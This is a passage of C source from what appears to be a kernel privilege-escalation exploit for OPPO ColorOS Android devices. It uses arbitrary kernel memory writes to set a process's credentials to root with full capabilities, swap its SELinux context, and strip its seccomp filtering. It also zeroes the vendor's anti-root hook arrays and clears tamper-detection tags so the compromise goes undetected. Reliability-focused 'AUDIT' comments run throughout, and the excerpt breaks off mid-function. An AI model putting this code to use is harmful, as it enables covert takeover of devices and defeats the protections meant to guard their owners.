 * actually live. `init_module() == 0` only means "some module was accepted";
 * handoff §11.8 documents a whole run where the load was skipped silently
 * while the exploit printed 【7/7 获取ROOT】成功. /proc/modules is the signal
 * the operator discipline already trusts.
 */
static int ksu_module_present(void) {
  /*
   * AUDIT H-4 (round 2, 2026-12-05): this used to read /proc/modules ONCE into
   * an 8 KiB buffer. seq_file caps a read at the requested size, and this SKU
   * exposes ~50 KiB of modules, so a live kernelsu that sorted past the first
   * chunk read as "no module" → magica_done=0 → the exploit printed ROOT 失败
   * on a working run. Stream the whole file instead.
   */
  return proc_modules_has("kernelsu");
}

/*
 * AUDIT C-4 (2026-12-05): validate an oplus hook-array slot before zeroing
 * it. The address comes from a /proc/kallsyms text scan performed by the
 * child, so treat it as untrusted:
 *   - must be a kernel pointer inside the (KASLR-resolved) image span,
 *   - must be 16-byte aligned (the array stride),
 *   - kaslr must be resolved, otherwise the span test is meaningless.
 * A wrong address here zeroes 8 bytes of arbitrary kernel .data and the
 * kernel panics on oops.
 */
static int hook_slot_is_writable(uintptr_t slot) {
  if (!kaslr_done || kaslr_base == 0) {
    return 0;
  }
  if (!is_kernel_ptr(slot) || (slot & 0xf) != 0) {
    return 0;
  }
  if (slot < kaslr_base || slot >= kaslr_base + SG_KIMAGE_SPAN) {
    return 0;
  }
  return 1;
}

int collect_root_child(int fd) {
  if (!root_shared) {
    return 0;
  }
  int child_gone = 0;
  atomic_store(&root_shared->go, 1);

  /* oplus anti-root neutralization (oppo-unhook parity): the child scans
   * kallsyms BEFORE its setuid(0) and stores the hook-array addresses.
   * Zero the function pointers (8B @ 16B stride × 16 entries) so the
   * ColorOS security module no longer intercepts — no watchdog reboot, no
   * newly-spawned-app kills. Hook arrays live in kernel image .data:
   * configfs write, NOT pipe (pipe on image pages panics on PKJ110). */
  /* AUDIT R42: wait up to 20s for hooks_ready, abort early if child exits. */
  for (int i = 0; i < 20000; i++) {
    if (atomic_load(&root_shared->hooks_ready)) {
      break;
    }
    if (root_child_pid > 0) {
      int st = 0;
      pid_t wp = waitpid(root_child_pid, &st, WNOHANG);
      if (wp == root_child_pid || (wp < 0 && errno != EINTR)) {
        child_gone = 1;
        root_child_pid = -1;
        break;
      }
    }
    usleep(1000);
  }
  /* AUDIT H-0d (round 2): function-scope so the final hooks_zeroed decision
   * (below the if/else) can require BOTH arrays fully cleared. */
  int pre_zeroed = 0;
  int post_zeroed = 0;
  /* AUDIT R42: only a normal hooks_ready == 1 is valid (child sends -1 on error). */
  if (!child_gone && atomic_load(&root_shared->hooks_ready) == 1) {
    uint64_t zero = 0;
    uint64_t verify = 0;
    int zeroed = 0;
    /* AUDIT: 8 entries (oppo-unhook default entry_cnt), NOT 16 — zeroing
     * beyond the array corrupts adjacent kernel .data. */
    /*
     * AUDIT C-4 (2026-12-05): these addresses come from a text scan of
     * /proc/kallsyms in the child and were used with NO validation. Zeroing
     * 8 x 16 bytes at a wrong address destroys 128 bytes of kernel .data and
     * panics on oops. Validate address class, 16-byte alignment and image
     * span before every slot, and read back each write.
     */
    if (root_shared->hooks_pre_addr) {
      for (int e = 0; e < 8; e++) {
        uintptr_t slot =
            (uintptr_t)root_shared->hooks_pre_addr + (uintptr_t)(e * 16);
        if (!hook_slot_is_writable(slot)) {
          pr_warning("root oplus pre-hook slot %d rejected @ %016llx "
                     "(bad class/align/span) — aborting zeroing\n",
                     e, (unsigned long long)slot);
          fsync(STDERR_FILENO);
          break;
        }
        if (configfs_write_once(fd, slot, &zero, sizeof(zero)) ==
                (ssize_t)sizeof(zero) &&
            configfs_read_once(fd, slot, &verify, sizeof(verify)) ==
                (ssize_t)sizeof(verify) &&
            verify == 0) {
          zeroed++;
        } else {
          pr_warning("root oplus pre-hook slot %d write/readback failed "
                     "@ %016llx\n", e, (unsigned long long)slot);
          fsync(STDERR_FILENO);
        }
      }
      pr_info("root oplus pre-hook zeroed %d/8 @ %016llx\n", zeroed,
              (unsigned long long)root_shared->hooks_pre_addr);
      fsync(STDERR_FILENO);
      pre_zeroed = zeroed;
      if (zeroed != 8) {
        pr_warning("root oplus pre-hook neutralization INCOMPLETE (%d/8)\n",
                   zeroed);
        fsync(STDERR_FILENO);
      }
    }
    zeroed = 0;
    if (root_shared->hooks_post_addr) {
      for (int e = 0; e < 8; e++) {
        uintptr_t slot =
            (uintptr_t)root_shared->hooks_post_addr + (uintptr_t)(e * 16);
        if (!hook_slot_is_writable(slot)) {
          pr_warning("root oplus post-hook slot %d rejected @ %016llx "
                     "(bad class/align/span) — aborting zeroing\n",
                     e, (unsigned long long)slot);
          fsync(STDERR_FILENO);
          break;
        }
        if (configfs_write_once(fd, slot, &zero, sizeof(zero)) ==
                (ssize_t)sizeof(zero) &&
            configfs_read_once(fd, slot, &verify, sizeof(verify)) ==
                (ssize_t)sizeof(verify) &&
            verify == 0) {
          zeroed++;
        } else {
          pr_warning("root oplus post-hook slot %d write/readback failed "
                     "@ %016llx\n", e, (unsigned long long)slot);
          fsync(STDERR_FILENO);
        }
      }
      pr_info("root oplus post-hook zeroed %d/8 @ %016llx\n", zeroed,
              (unsigned long long)root_shared->hooks_post_addr);
      fsync(STDERR_FILENO);
      post_zeroed = zeroed;
      if (zeroed != 8) {
        pr_warning("root oplus post-hook neutralization INCOMPLETE (%d/8)\n",
                   zeroed);
        fsync(STDERR_FILENO);
      }
    }
  } else {
    pr_warning("root child kallsyms scan timeout/error or child exited — "
               "NOT setting hooks_zeroed=1 (child will refuse setuid)\n");
    fsync(STDERR_FILENO);
  }
  /*
   * AUDIT H-0d (round 2, 2026-12-05): this used to be an unconditional
   * `atomic_store(&root_shared->hooks_zeroed, 1)`, so the child went on to
   * setuid(0) with every anti-root kprobe still live in two cases: the scan
   * timed out, and the scan completed but found neither symbol (pre==post==0,
   * both zeroing blocks skipped, not even a warning). Only report "zeroed"
   * when we actually verified every slot of every array we found.
   */
  {
    int all_ok = 0;
    // AUDIT R42: check shared kallsyms timeout flag visible across fork.
    int shm_timed_out =
        (g_kallsyms_timed_out_shm && *g_kallsyms_timed_out_shm) ? 1 : 0;
    if (!child_gone && atomic_load(&root_shared->hooks_ready) == 1 &&
        !shm_timed_out) {
      int want = 0, got = 0;
      if (root_shared->hooks_pre_addr) {
        want += 8;
        got += pre_zeroed;
      }
      if (root_shared->hooks_post_addr) {
        want += 8;
        got += post_zeroed;
      }
      all_ok = (want > 0 && got == want);
      if (want == 0) {
        pr_warning("root child: neither oplus hook array was located — "
                   "tamper detection may fire\n");
        fsync(STDERR_FILENO);
      } else if (got != want) {
        pr_warning("root child: oplus hooks only %d/%d zeroed — tamper "
                   "detection may fire\n", got, want);
        fsync(STDERR_FILENO);
      }
    }
    /* AUDIT R42: non-zero refusal code (-1) wakes the child's wait immediately,
     * and the child only proceeds on hooks_zeroed == 1. */
    atomic_store(&root_shared->hooks_zeroed, all_ok ? 1 : -1);
  }

  /*
   * AUDIT A-12 (round 25, 2026-12-12): the child may run the Magica stages,
   * and those are legitimately slower than the old 20 s ceiling:
   *   magica_install_kernelsu_aso probe loop : 60 x 500 ms = 30 s
   *   magica_try_load confirmation loop      : 60 x 100 ms ~=  6 s
   *   adb-root props / prop-area chmod       :             ~1-2 s
   * i.e. ~36-38 s worst case. Waiting only 20 s made the parent declare
   * "ROOT failed" while the child was still working, then leave an orphaned
   * root child running (and, with GHOSTLOCK_MAGICA_SOFT_REBOOT=1, additionally
   * block in waitpid() for up to another 120 s).
   *
   * The budget must also fit the launcher: start.sh kills at 115 s, and the
   * slide stage plus the FOPS route consume most of it before we get here, so
   * this cannot simply be raised to cover the absolute worst case. 45 s covers
   * the 36 s stage ceiling with margin while staying inside a run that reached
   * this point; if it still times out we now kill the child instead of
   * leaking it (see below).
   */
  /* AUDIT R42: WNOHANG liveness check in the done wait loop — if the child
   * exits (e.g. refused hooks with _exit(4) before setting done, or crashed),
   * break out immediately instead of waiting the full 45s. */
  for (int i = 0; i < 45000; i++) {
    if (atomic_load(&root_shared->done)) {
      break;
    }
    if (!child_gone && root_child_pid > 0) {
      int st = 0;
      pid_t wp = waitpid(root_child_pid, &st, WNOHANG);
      if (wp == root_child_pid || (wp < 0 && errno != EINTR)) {
        child_gone = 1;
        root_child_pid = -1;
        pr_warning("root child: exited early while waiting for done "
                   "(st=0x%x) — stop waiting\n", st);
        break;
      }
    }
    usleep(1000);
  }
  if (!atomic_load(&root_shared->done)) {
    /*
     * AUDIT A-12: do not leave a root-credentialled child behind after
     * declaring failure — it may later load KSU / flip props / (with
     * SOFT_REBOOT) kill zygote, all after the parent has restored misc.fops
     * and reported failure. Kill and bounded-reap it.
     */
    if (root_child_pid > 0) {
      pr_warning("root child: still running after 45s — killing pid=%d "
                 "(reporting failure)\n", (int)root_child_pid);
      fsync(STDERR_FILENO);
      // AUDIT R42: bounded 5s WNOHANG reap after SIGKILL (D-state safe).
      root_kill_and_reap_bounded(root_child_pid, 5000);
      root_child_pid = -1;
    }
    return 0;
  }

  struct root_report report = root_shared->report;
  root_uid_after = report.uid_after;
  root_magica_done = report.magica_done;
  /* round 30 (M-2): mirror the child's su proof (see su_executable_available
   * and install_embedded_su) to a global the verdict in main.c can read. */
  root_su_verified = report.su_verified;
  setgid_ret = report.setgid_ret;
  setuid_ret = report.setuid_ret;
  setenforce_ret = report.setenforce_ret;
  setenforce_errno = report.setenforce_errno;
  /* AUDIT R42: magica_parked uses the exact same condition as the child's park
   * gate (report.magica_done == 1 && soft_rb enabled). Non-parked reap uses a
   * bounded 15s WNOHANG loop with a SIGKILL + 5s WNOHANG fallback. */
  char *soft_rb = getenv("GHOSTLOCK_MAGICA_SOFT_REBOOT");
  int magica_parked = (report.magica_done == 1) && soft_rb && soft_rb[0] == '1' &&
                      root_child_pid > 0 && !child_gone;
  if (!magica_parked && root_child_pid > 0) {
    int reaped = 0;
    for (int i = 0; i < 150; i++) {
      int st = 0;
      pid_t wp = waitpid(root_child_pid, &st, WNOHANG);
      if (wp == root_child_pid || (wp < 0 && errno != EINTR)) {
        reaped = 1;
        break;
      }
      usleep(100000);
    }
    if (!reaped) {
      pr_warning("root child: not reaped within 15s — sending SIGKILL\n");
      root_kill_and_reap_bounded(root_child_pid, 5000);
    }
    root_child_pid = -1;
  }
  return report.uid_after == 0 && report.euid_after == 0 &&
         report.gid_after == 0 && report.egid_after == 0;
}

/* Fire the deferred zygote soft reboot — call ONLY after try_cfi_stage
 * restored and verified the real misc.fops (cfi_stage_done or its fail
 * path ran). Returns 1 if the signal was sent. */
int fire_magica_soft_reboot(void) {
  if (!root_shared || root_child_pid <= 0) {
    return 0;
  }
  char *soft_rb = getenv("GHOSTLOCK_MAGICA_SOFT_REBOOT");
  if (!soft_rb || soft_rb[0] != '1') {
    return 0; /* default off — no parked child to signal */
  }
  if (!root_shared->report.magica_done ||
      !atomic_load(&root_shared->done)) {
    return 0;
  }
  atomic_store(&root_shared->soft_reboot_go, 1);
  /* round 32 (CROSS-F4): retry on EINTR; the child may take a moment to
   * notice soft_reboot_go, and a spurious signal must not abandon the reap.
   * The PID is only cleared once the wait has actually finished (or the child
   * is not ours any more, i.e. a non-EINTR error). */
  while (waitpid(root_child_pid, NULL, 0) < 0 && errno == EINTR) {
    /* retry */
  }
  root_child_pid = 0;
  return 1;
}

uint64_t find_task_by_tgid(int fd, uint32_t want_tgid) {
  uint64_t head = data_addr(INIT_TASK_TASKS);
  uint64_t canonical_head = canon_addr(INIT_TASK_TASKS);
  /* head/init_task are .data pages: configfs read (pipe read of image
   * pages fails). Other tasks are slab: pipe read (configfs read of slab
   * panics HARDENED_USERCOPY). */
  uint64_t entry = kernel_read64(fd, head);
  task_walk_iters = 0;
  task_walk_last_entry = 0;
  task_walk_last_pid = 0;
  task_walk_last_tgid = 0;

  for (int i = 0; i < 4096; i++) {
    task_walk_iters = i + 1;
    task_walk_last_entry = entry;
    if (entry == canonical_head || entry == head) {
      break;
    }
    if (!is_direct_ptr(entry)) {
      break;
    }

    uint64_t task = entry - TASK_TASKS_OFF;
    /* AUDIT R42: drop hardcoded i==0 is_init. Only trust canonical KIMAGE VA
     * task == canon_addr(INIT_TASK) or list entry == canonical_head. */
    int is_init = (task == canon_addr(INIT_TASK)) || (entry == canonical_head);
    uint32_t pid = 0, tgid = 0;
    int ids_ok = 0;
    char comm[TASK_COMM_LEN + 1];
    memset(comm, 0, sizeof(comm));
    if (is_init) {
      uint64_t p64 = 0, t64 = 0;
      int pok = kernel_read_data(fd, task + TASK_PID_OFF, &p64, sizeof(p64)) ==
                (ssize_t)sizeof(p64);
      int tok = kernel_read_data(fd, task + TASK_TGID_OFF, &t64, sizeof(t64)) ==
                (ssize_t)sizeof(t64);
      pid = (uint32_t)p64;
      tgid = (uint32_t)t64;
      kernel_read_data(fd, task + TASK_COMM_OFF, comm, TASK_COMM_LEN);
      ids_ok = pok && tok;
    } else {
      // AUDIT R42: confirm pipe reads succeeded before using pid/tgid.
      int pok = pipe_phys_read_data(fd, task + TASK_PID_OFF, &pid, sizeof(pid));
      int tok = pipe_phys_read_data(fd, task + TASK_TGID_OFF, &tgid, sizeof(tgid));
      pipe_phys_read_data(fd, task + TASK_COMM_OFF, comm, TASK_COMM_LEN);
      ids_ok = pok && tok;
    }
    task_walk_last_pid = pid;
    task_walk_last_tgid = tgid;
    if (i < 3) {
      pr_info("root walk i=%d entry=%016llx task=%016llx pid=%u tgid=%u "
              "comm=%.16s is_init=%d\n",
              i, (unsigned long long)entry, (unsigned long long)task, pid,
              tgid, comm, is_init);
      fsync(STDERR_FILENO);
    }

    if (ids_ok && (tgid == want_tgid || pid == want_tgid)) {
      found_task_pid = pid;
      found_task_tgid = tgid;
      memcpy(found_task_comm, comm, sizeof(found_task_comm));
      return task;
    }

    /* Link walk: init_task's tasks.next is .data (configfs); other tasks'
     * tasks.next are slab (pipe). AUDIT R42: stop if next read fails. */
    uint64_t next_entry = 0;
    if (is_init) {
      if (kernel_read_data(fd, task + TASK_TASKS_OFF, &next_entry,
                           sizeof(next_entry)) != (ssize_t)sizeof(next_entry)) {
        break;
      }
    } else {
      if (!pipe_phys_read_data(fd, task + TASK_TASKS_OFF, &next_entry,
                               sizeof(next_entry))) {
        break;
      }
    }
    entry = next_entry;
  }

  return 0;
}

#define CRED_IDS_SIZE (CRED_SECUREBITS_OFF - CRED_UID_OFF) /* 32 bytes uid..fsgid */

int patch_cred_identity(int fd, uintptr_t cred) {
  if (!is_direct_ptr(cred)) {
    return 0;
  }

  /* AUDIT R42: backup original uid/gid block, securebits and caps first. */
  uint8_t ids_before[CRED_IDS_SIZE];
  uint32_t securebits_before = 0;
  uint64_t caps_before[CRED_CAP_WORDS];
  if (!pipe_phys_read_data(fd, cred + CRED_UID_OFF, ids_before,
                           sizeof(ids_before)) ||
      !pipe_phys_read_data(fd, cred + CRED_SECUREBITS_OFF, &securebits_before,
                           sizeof(securebits_before)) ||
      !pipe_phys_read_data(fd, cred + CRED_CAPS_OFF, caps_before,
                           sizeof(caps_before))) {
    return 0;
  }

  /* Write securebits + caps FIRST; zeroing uid..fsgid goes LAST so a failure
   * mid-way never leaves an unprivileged-cap uid-0 cred. Roll back on error. */
  uint32_t securebits = 0;
  if (!pipe_phys_write_data(
          fd, cred + CRED_SECUREBITS_OFF, &securebits, sizeof(securebits))) {
    goto rollback_identity;
  }

  uint64_t caps[CRED_CAP_WORDS] = {
    CAP_FULL, CAP_FULL, CAP_FULL, CAP_FULL, CAP_FULL,
  };
  if (!pipe_phys_write_data(fd, cred + CRED_CAPS_OFF, caps, sizeof(caps))) {
    goto rollback_identity;
  }

  uint64_t caps_after[CRED_CAP_WORDS] = {0};
  if (!pipe_phys_read_data(
          fd, cred + CRED_CAPS_OFF, caps_after, sizeof(caps_after))) {
    goto rollback_identity;
  }
  for (size_t i = 0; i < CRED_CAP_WORDS; i++) {
    if (caps_after[i] != CAP_FULL) {
      pr_info("root cap verify failed cred=%016llx idx=%zu got=%016llx want=%016llx\n",
              (unsigned long long)cred, i, (unsigned long long)caps_after[i],
              (unsigned long long)CAP_FULL);
      goto rollback_identity;
    }
  }

  // AUDIT R42: zero the 32-byte uid..fsgid block in the LAST step.
  {
    uint8_t zero_ids[CRED_IDS_SIZE];
    memset(zero_ids, 0, sizeof(zero_ids));
    if (!pipe_phys_write_data(fd, cred + CRED_UID_OFF, zero_ids,
                              sizeof(zero_ids))) {
      goto rollback_identity;
    }
  }
  return 1;

rollback_identity:
  pr_warning("root patch_cred_identity failed cred=%016llx — attempting backup rollback\n",
             (unsigned long long)cred);
  (void)pipe_phys_write_data(fd, cred + CRED_SECUREBITS_OFF, &securebits_before,
                             sizeof(securebits_before));
  (void)pipe_phys_write_data(fd, cred + CRED_CAPS_OFF, caps_before,
                             sizeof(caps_before));
  (void)pipe_phys_write_data(fd, cred + CRED_UID_OFF, ids_before,
                             sizeof(ids_before));
  return 0;
}

int patch_cred_sid(int fd, uintptr_t cred) {
  uint64_t security = pipe_read64(fd, cred + CRED_SECURITY_OFF);
  if (!is_direct_ptr(security)) {
    pr_info("root bad cred security cred=%016llx security=%016llx\n",
            (unsigned long long)cred, (unsigned long long)security);
    return 0;
  }

  uint32_t sid_pair[2] = {
    target_cred_osid, target_cred_sid,
  };
  uintptr_t osid_addr =
    security + selinux_cred_blob_off + SELINUX_CRED_OSID_OFF;
  return pipe_phys_write_data(fd, osid_addr, sid_pair, sizeof(sid_pair));
}

int patch_cred_object(int fd, uintptr_t cred) {
  // AUDIT R42: write SID while uid is still original (before uid=0), back it
  // up so we can restore it if the identity patch fails and rolls back.
  uint64_t security = pipe_read64(fd, cred + CRED_SECURITY_OFF);
  uint32_t sid_before[2] = {0, 0};
  if (is_direct_ptr(security)) {
    (void)pipe_phys_read_data(
        fd, security + selinux_cred_blob_off + SELINUX_CRED_OSID_OFF,
        sid_before, sizeof(sid_before));
  }
  if (!patch_cred_sid(fd, cred)) {
    return 0;
  }
  if (!patch_cred_identity(fd, cred)) {
    if (is_direct_ptr(security)) {
      (void)pipe_phys_write_data(
          fd, security + selinux_cred_blob_off + SELINUX_CRED_OSID_OFF,
          sid_before, sizeof(sid_before));
    }
    return 0;
  }
  return 1;
}

static int patch_task_seccomp(int fd, uintptr_t task) {
  if (!is_direct_ptr(task)) {
    return 0;
  }

  uintptr_t flags_addr = task + TASK_THREAD_INFO_FLAGS_OFF;
  uintptr_t atomic_flags_addr = task + TASK_ATOMIC_FLAGS_OFF;
  uintptr_t seccomp_addr = task + TASK_SECCOMP_OFF;

  uint64_t flags_before = pipe_read64(fd, flags_addr);
  uint64_t atomic_before = pipe_read64(fd, atomic_flags_addr);
  uint32_t mode_before = pipe_read32(fd, seccomp_addr + SECCOMP_MODE_OFF);
  uint32_t count_before =
    pipe_read32(fd, seccomp_addr + SECCOMP_FILTER_COUNT_OFF);
  uint64_t filter_before = pipe_read64(fd, seccomp_addr + SECCOMP_FILTER_OFF);

  uint64_t flags_want = flags_before & ~(1ULL << TIF_SECCOMP_BIT);
  uint64_t atomic_want = atomic_before & ~(1ULL << PFA_NO_NEW_PRIVS_BIT);
  uint32_t zero32 = 0;
  uint64_t zero64 = 0;

  int ok = 1;
  if (flags_want != flags_before) {
    ok &= pipe_write64(fd, flags_addr, flags_want);
  }
  if (atomic_want != atomic_before) {
    ok &= pipe_write64(fd, atomic_flags_addr, atomic_want);
  }
  ok &= pipe_phys_write_data(
    fd, seccomp_addr + SECCOMP_MODE_OFF, &zero32, sizeof(zero32));
  ok &= pipe_phys_write_data(
    fd, seccomp_addr + SECCOMP_FILTER_COUNT_OFF, &zero32, sizeof(zero32));
  ok &= pipe_phys_write_data(
    fd, seccomp_addr + SECCOMP_FILTER_OFF, &zero64, sizeof(zero64));

  uint64_t flags_after = pipe_read64(fd, flags_addr);
  uint64_t atomic_after = pipe_read64(fd, atomic_flags_addr);
  uint32_t mode_after = pipe_read32(fd, seccomp_addr + SECCOMP_MODE_OFF);
  uint32_t count_after = pipe_read32(fd, seccomp_addr + SECCOMP_FILTER_COUNT_OFF);
  uint64_t filter_after = pipe_read64(fd, seccomp_addr + SECCOMP_FILTER_OFF);

  pr_info("root seccomp patched ok=%d flags=%016llx/%016llx "
          "atomic=%016llx/%016llx mode=%u/%u count=%u/%u "
          "filter=%016llx/%016llx\n",
          ok, (unsigned long long)flags_before,
          (unsigned long long)flags_after,
          (unsigned long long)atomic_before,
          (unsigned long long)atomic_after, mode_before, mode_after,
          count_before, count_after, (unsigned long long)filter_before,
          (unsigned long long)filter_after);

  int tif_clear = (flags_after & (1ULL << TIF_SECCOMP_BIT)) == 0;
  int nnp_clear = (atomic_after & (1ULL << PFA_NO_NEW_PRIVS_BIT)) == 0;
  return ok && tif_clear && nnp_clear && mode_after == 0 &&
         count_after == 0 && filter_after == 0;
}

int install_android_root(int fd) {
  root_uid_before = getuid();
  pr_info("root enter uid=%u\n", root_uid_before);
  fsync(STDERR_FILENO);
  if (!spawn_root_child()) {
    pr_info("root spawn failed child=%d\n", root_child_pid);
    goto fail_root; // AUDIT R42
  }
  pr_info("root spawned child=%d\n", root_child_pid);
  fsync(STDERR_FILENO);

  uintptr_t selinux_addr = data_addr(SELINUX_ENFORCING);
  /* .data pages (selinux_state/blob/init_task) MUST use configfs: pipe
   * read of image pages panics on PKJ110 (crash right after spawn).
   * Slab objects (task/cred) use pipe (works after O_NONBLOCK fix). */
  /*
   * AUDIT H-4 (2026-12-05): this read result used to be ignored. On failure
   * selinux_before kept its 0xff initialiser, which is != 0, so the restore
   * path later wrote 0xff into selinux_state — turning a deliberately
   * permissive device into enforcing. Refuse to guess.
   */
  if (kernel_read_data(fd, selinux_addr, &selinux_before,
                       sizeof(selinux_before)) !=
      (ssize_t)sizeof(selinux_before)) {
    pr_warning("root: cannot read selinux_state before patching (%d) — "
               "aborting to avoid an unverified SELinux restore\n", errno);
    fsync(STDERR_FILENO);
    goto fail_root; // AUDIT R42
  }
  pr_info("root selinux_before=%u\n", selinux_before);
  fsync(STDERR_FILENO);
  {
    uint32_t blob = 0;
    if (kernel_read_data(fd, data_addr(SELINUX_BLOB_SIZES), &blob,
                         sizeof(blob)) == (ssize_t)sizeof(blob)) {
      selinux_cred_blob_off = blob;
    } else {
      selinux_cred_blob_off = 0;
    }
  }
  /*
   * a.so uses init's selinux sid as the target (not kernel sid=1). A
   * kernel-domain sid on a shell child trips ColorOS vendor hooks: the
   * tamper tag gets set, the watchdog fires the 15s reboot, and newly
   * spawned apps get killed at startup. init's sid is a legitimate
   * privileged domain that ColorOS accepts. Fall back to KERNEL_SID if
   * the init read fails.
   *
   * init_task base = INIT_TASK_TASKS - TASK_TASKS_OFF (INIT_TASK_TASKS is
   * the verified symbol — the walk in run89-91 died on init, and the
   * INIT_TASK base symbol drifted). init lives in .data → configfs only.
   */
  target_cred_osid = SELINUX_KERNEL_SID;
  target_cred_sid = SELINUX_KERNEL_SID;
  {
    uintptr_t init_task_base = data_addr(INIT_TASK_TASKS) - TASK_TASKS_OFF;
    uintptr_t init_cred = kernel_read64(fd, init_task_base + TASK_CRED_OFF);
    /* AUDIT BUG-4: init_cred is the static .data structure → configfs is
     * fine for the pointers, BUT init_sec (cred->security) points at the
     * SELinux cred blob which is a kmalloc SLAB object — configfs reads
     * of slab hit HARDENED_USERCOPY (run20 lesson). The osid/sid values
     * MUST go through pipe physrw (same path as the child cred reads;
     * pipe physrw is already proven at this point). */
    if (is_kernel_ptr(init_cred)) {
      uintptr_t init_sec = kernel_read64(fd, init_cred + CRED_SECURITY_OFF);
      if (is_kernel_ptr(init_sec)) {
        uint32_t osid = pipe_read32(
            fd, init_sec + selinux_cred_blob_off + SELINUX_CRED_OSID_OFF);
        uint32_t sid = pipe_read32(
            fd, init_sec + selinux_cred_blob_off + SELINUX_CRED_SID_OFF);
        if (osid != 0 && sid != 0) {
          target_cred_osid = osid;
          target_cred_sid = sid;
          pr_info("root using init selinux sid osid=%u sid=%u\n", osid,
                  sid);
          fsync(STDERR_FILENO);
        } else {
          pr_warning("root init sid pipe read failed init_sec=%016llx "
                     "osid=%u sid=%u (staying on KERNEL_SID)\n",
                     (unsigned long long)init_sec, osid, sid);
          fsync(STDERR_FILENO);
        }
      }
    }
  }

  init_tasks_prev = kernel_read64(fd, data_addr(INIT_TASK_TASKS) + 8);
  pr_info("root init_tasks_prev=%016llx selinux_before=%u blob_off=%u\n",
          (unsigned long long)init_tasks_prev, selinux_before,
          selinux_cred_blob_off);
  fsync(STDERR_FILENO);
  if (!is_direct_ptr(current_task_addr)) {
    current_task_addr = 0;
  }

  if (!is_direct_ptr(init_tasks_prev)) {
    pr_info("root bad init_tasks_prev=%016llx selinux_before=%u\n",
            (unsigned long long)init_tasks_prev, selinux_before);
    goto fail_root; // AUDIT R42
  }
  current_task_addr = init_tasks_prev - TASK_TASKS_OFF;
  pr_info("root current_task=%016llx\n",
          (unsigned long long)current_task_addr);
  fsync(STDERR_FILENO);

  /* current_task_addr may be init_task (.data) — configfs; else slab —
   * pipe (configfs slab read panics HARDENED_USERCOPY). */
  if (current_task_addr == canon_addr(INIT_TASK)) { // AUDIT R42: canonical KIMAGE VA
    uint64_t pid64 = 0, tgid64 = 0;
    kernel_read_data(fd, current_task_addr + TASK_PID_OFF, &pid64,
                     sizeof(pid64));
    found_task_pid = (uint32_t)pid64;
    kernel_read_data(fd, current_task_addr + TASK_TGID_OFF, &tgid64,
                     sizeof(tgid64));
    found_task_tgid = (uint32_t)tgid64;
    memset(found_task_comm, 0, sizeof(found_task_comm));
    kernel_read_data(fd, current_task_addr + TASK_COMM_OFF,
                     found_task_comm, TASK_COMM_LEN);
  } else {
    found_task_pid = pipe_read32(fd, current_task_addr + TASK_PID_OFF);
    found_task_tgid = pipe_read32(fd, current_task_addr + TASK_TGID_OFF);
    memset(found_task_comm, 0, sizeof(found_task_comm));
    pipe_phys_read_data(fd, current_task_addr + TASK_COMM_OFF,
                        found_task_comm, TASK_COMM_LEN);
  }
  if (found_task_tgid != (uint32_t)root_child_pid) {
    current_task_addr = find_task_by_tgid(fd, (uint32_t)root_child_pid);
    if (!is_direct_ptr(current_task_addr)) {
      pr_info("root task walk failed want=%u iters=%d last=%016llx pid=%u tgid=%u\n",
              (uint32_t)root_child_pid, task_walk_iters,
              (unsigned long long)task_walk_last_entry, task_walk_last_pid,
              task_walk_last_tgid);
      goto fail_root; // AUDIT R42
    }
  }

  uintptr_t real_cred_slot = current_task_addr + TASK_REAL_CRED_OFF;
  current_real_cred_addr = pipe_read64(fd, real_cred_slot);
  current_cred_addr = pipe_read64(fd, current_task_addr + TASK_CRED_OFF);
  if (!is_direct_ptr(current_real_cred_addr) ||
      !is_direct_ptr(current_cred_addr)) {
    // AUDIT R42: refuse to patch cred pointers that failed pipe readback.
    pr_warning("root invalid cred addrs real=%016llx cred=%016llx\n",
               (unsigned long long)current_real_cred_addr,
               (unsigned long long)current_cred_addr);
    goto fail_root;
  }
  uintptr_t cred_security_slot = current_cred_addr + CRED_SECURITY_OFF;
  uintptr_t real_security_slot = current_real_cred_addr + CRED_SECURITY_OFF;
  current_cred_security_addr = pipe_read64(fd, cred_security_slot);
  current_real_cred_security_addr = pipe_read64(fd, real_security_slot);
  uintptr_t sid_off = selinux_cred_blob_off + SELINUX_CRED_SID_OFF;
  if (is_direct_ptr(current_cred_security_addr)) {
    uintptr_t sid_addr = current_cred_security_addr + sid_off;
    cred_sid_before = pipe_read32(fd, sid_addr);
  }
  if (is_direct_ptr(current_real_cred_security_addr)) {
    uintptr_t sid_addr = current_real_cred_security_addr + sid_off;
    real_cred_sid_before = pipe_read32(fd, sid_addr);
  }
  uint64_t cred_caps_before[CRED_CAP_WORDS] = {0};
  uint64_t real_caps_before[CRED_CAP_WORDS] = {0};
  pipe_phys_read_data(
      fd, current_cred_addr + CRED_CAPS_OFF, cred_caps_before,
      sizeof(cred_caps_before));
  pipe_phys_read_data(
      fd, current_real_cred_addr + CRED_CAPS_OFF, real_caps_before,
      sizeof(real_caps_before));
  if (!patch_cred_object(fd, current_cred_addr)) {
    pr_info("root patch cred failed cred=%016llx\n",
            (unsigned long long)current_cred_addr);
    goto fail_root; // AUDIT R42
  }
  if (current_real_cred_addr != current_cred_addr &&
      !patch_cred_object(fd, current_real_cred_addr)) {
    pr_info("root patch real_cred failed real=%016llx\n",
            (unsigned long long)current_real_cred_addr);
    goto fail_root; // AUDIT R42
  }

  if (!patch_task_seccomp(fd, current_task_addr)) {
    pr_info("root patch seccomp failed task=%016llx\n",
            (unsigned long long)current_task_addr);
    goto fail_root; // AUDIT R42
  }

  /*
   * vr detag (a.so install_android_root): clear the ColorOS vendor
   * detection bytes in the task header (task+6 and task+0x2c — inside
   * thread_info's vendor area). ColorOS kernel hooks set these when a
   * process tampers with creds/selinux; its watchdog reads them to fire
   * the 15s tamper-reboot AND the same tag makes newly spawned apps get
   * killed at startup (observed: every non-running app crashes after our
   * soft reboot while a.so recovers). Clear both bytes after patching,
   * verify read-back like a.so ("root vr detag").
   */
  {
    /* a.so vr detag parity (Ghidra install_android_root @0x11f14c):
     * THREE clears — tag_a@task+6, tag_b@task+0x2c AND bit10 (0x400 =
     * TIF_SYSCALL_TRACEPOINT) in thread_info.flags@task+0. Bit 10 is the
     * ColorOS syscall MONITORING flag: while set, the vendor tracepoint
     * hook watches this task's syscalls (the child's later setuid(0) /
     * setenforce(0)) → sets the tamper tags → watchdog reboot + newly
     * spawned apps killed at startup (应用闪退). Clearing it disables the
     * monitoring so the child's tampering is invisible to ColorOS. */
    uint64_t flags_before = pipe_read64(fd, current_task_addr);
    uint8_t tag_a = 0xff, tag_b = 0xff;
    pipe_phys_read_data(fd, current_task_addr + 6, &tag_a, 1);
    pipe_phys_read_data(fd, current_task_addr + 0x2c, &tag_b, 1);
